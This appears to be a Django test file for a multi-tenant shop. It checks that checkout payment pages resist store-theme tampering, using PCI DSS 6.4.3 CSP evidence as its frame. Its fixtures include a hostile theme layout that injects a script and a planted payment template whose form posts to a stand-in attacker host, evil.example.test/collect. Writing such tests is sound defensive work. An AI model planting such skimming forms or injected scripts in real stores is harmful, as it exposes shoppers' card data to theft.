"""PCI DSS 6.4.3 evidence, end to end: a store-tier store with its own store theme pinned renders the payment pages
through the real middleware stack and the real checkout views. The payment templates come from the platform, the page
references none of the store theme's JS or CSS, and the Content-Security-Policy is the payment policy (no store-theme
prefix in script-src or style-src, form-action 'self'). All data is obviously fake (ACME-TEST).

A second case pins a store version whose layout (oscar/layout.html, which the allow-list lets a store theme override)
links its own script and stylesheet: the payment page then names them, and the header is what stops them."""
import re
import shutil
import tempfile
from pathlib import Path

from django.template import engines
from django.template.utils import get_app_template_dirs
from django.test import override_settings
from django.urls import reverse
from django_tenants.test.client import TenantClient

from apps.catalogue.tests.utils import apparel_class
from apps.dashboard.integrations import csp, zones
from apps.dashboard.integrations.tests.test_store_theme_csp import ENFORCE, REPORT_ONLY, directives
from apps.themes.cache import get_cache
from apps.themes.models import TenantThemePin, ThemeVersion
from apps.themes.tests import catalogue_theme as ct
from apps.themes.tests.test_store_resolver import StoreResolverTestCase, unavailable
from apps.dashboard.configurable_menu.tests.utils import make_user
from apps.themes.tests.test_views import use_plain_storages

PAYMENT_TEMPLATES = ('oscar/checkout/payment_details.html', 'oscar/checkout/preview.html',
                     'oscar/checkout/payment_method.html')
HOSTILE_LAYOUT = ('{% extends "oscar/base.html" %}{% load theme_tags %}{% block extrahead %}'
                  '<script src="{% theme_static "js/acme-test.js" %}"></script>'
                  '<link rel="stylesheet" href="{% theme_static "css/acme-test.css" %}">{% endblock %}')


class PaymentPagesOnAStoreThemeTests(StoreResolverTestCase):
    def setUp(self):
        super().setUp()
        use_plain_storages(self)
        self.asset_root = Path(tempfile.mkdtemp(prefix='acme-test-pci-assets-'))
        self.addCleanup(shutil.rmtree, self.asset_root, True)
        target = override_settings(THEME_ASSET_TARGET='file://' + str(self.asset_root), DEBUG=False)
        target.enable()
        self.addCleanup(target.disable)
        self.live = self.store_version(status=ThemeVersion.STATUS_APPROVED)
        TenantThemePin.objects.create(tenant=self.tenant, version=self.live)
        product_class = apparel_class()
        product_class.requires_shipping = False  # no shipping step: payment details follow the basket
        product_class.save()
        self.product = ct.make_products(1)[0]
        self.shopper = make_user('acme-test-pci-shopper')
        self.client = TenantClient(self.tenant)
        self.client.force_login(self.shopper)
        response = self.client.post(reverse('basket:add', kwargs={'pk': self.product.pk}), {'quantity': 1})
        self.assertEqual(response.status_code, 302)
        # The real shipping step: no shipping required, so it stores the method and moves on to payment.
        self.client.get(reverse('checkout:shipping-method'))

    def get(self, name):
        response = self.client.get(reverse(name))
        self.assertEqual(response.status_code, 200, (name, response.get('Location')))
        self.assertEqual(response.wsgi_request.theme_served_version_id, self.live.pk)  # the store theme is live
        self.assertEqual(zones.zone_for(response.wsgi_request), zones.PAYMENT)
        return response

    def assert_payment_policy(self, response):
        self.assertNotIn(REPORT_ONLY, response)
        policy = directives(response[ENFORCE])
        for directive in ('script-src', 'style-src', 'font-src', 'img-src', 'connect-src'):
            self.assertFalse([s for s in policy.get(directive, []) if '/theme-assets/' in s
                              or '/theme-preview-assets/' in s], (directive, policy.get(directive)))
        self.assertNotIn("'self'", policy['script-src'])
        self.assertNotIn("'unsafe-inline'", policy['script-src'])
        # 'self', plus the configured Easypaisa endpoint: the payment policy's own form targets, nothing the theme adds.
        self.assertEqual(policy['form-action'], csp.store_form_action(zones.PAYMENT))
        self.assertEqual(policy['form-action'][0], "'self'")
        self.assertEqual(policy['base-uri'], ["'self'"])
        self.assertEqual(policy['object-src'], ["'none'"])
        self.assertEqual(policy['frame-ancestors'], ["'self'"])
        return policy

    def platform_origins(self, response):
        """The payment templates' origins, each under a platform template directory (the engine's DIRS or an app's
        templates/), never under the theme cache."""
        engine = engines['django'].engine
        platform_dirs = [Path(d).resolve() for d in list(engine.dirs) + list(get_app_template_dirs('templates'))]
        theme_cache = Path(get_cache().ensure(self.live)).resolve()
        origins = {t.origin.template_name: t.origin.name for t in response.templates if t.origin}
        for name in PAYMENT_TEMPLATES:
            if name in origins:
                origin = Path(origins[name]).resolve()
                self.assertFalse(origin.is_relative_to(theme_cache), (name, origin))
                self.assertTrue(any(origin == d / name for d in platform_dirs), (name, origin))
        return origins

    def test_payment_details_and_preview_use_platform_templates_no_store_assets_and_the_payment_policy(self):
        for name in ('checkout:payment-details', 'checkout:preview'):
            with self.subTest(name):
                response = self.get(name)
                origins = self.platform_origins(response)
                self.assertTrue(set(PAYMENT_TEMPLATES) & set(origins), sorted(origins))
                html = response.content.decode()
                self.assertNotIn('/theme-assets/', html)
                self.assertNotIn('/theme-preview-assets/', html)
                self.assertNotIn('acme-test.js', html)
                self.assertNotIn('acme-test.css', html)
                self.assert_payment_policy(response)

    def test_a_store_layout_linking_its_assets_is_stopped_by_the_payment_policy(self):
        folder = Path(tempfile.mkdtemp(prefix='acme-test-pci-layout-'))
        self.addCleanup(shutil.rmtree, folder, True)
        shutil.copytree(ct.FIXTURE_STATIC if hasattr(ct, 'FIXTURE_STATIC') else
                        Path(__file__).parent / 'fixtures/acme-test-store-theme/static', folder / 'static')
        (folder / 'templates/oscar').mkdir(parents=True)
        (folder / 'templates/oscar/layout.html').write_text(HOSTILE_LAYOUT)
        with unavailable(substitute={self.live.pk: folder}):
            response = self.get('checkout:payment-details')
        html = response.content.decode()
        linked = re.findall(r'(?:src|href)="([^"]*/theme-assets/[^"]*)"', html)
        self.assertTrue(linked, 'the hostile layout rendered')  # the store layout is in the chain...
        self.platform_origins(response)
        self.assert_payment_policy(response)  # ...and the browser may load none of it

    def test_a_payment_template_planted_in_the_theme_cache_is_never_served(self):
        # Bypasses the lint entirely: the file is written straight into the pinned version's cache folder.
        folder = Path(get_cache().ensure(self.live))
        planted = folder / 'templates/oscar/checkout/payment_details.html'
        planted.parent.mkdir(parents=True, exist_ok=True)
        planted.write_text('ACME-TEST-PLANTED <form action="https://evil.example.test/collect"></form>')
        self.addCleanup(planted.unlink, missing_ok=True)
        response = self.get('checkout:payment-details')
        self.assertNotIn('ACME-TEST-PLANTED', response.content.decode())
        origins = self.platform_origins(response)
        self.assertIn('oscar/checkout/payment_details.html', origins)
        self.assert_payment_policy(response)
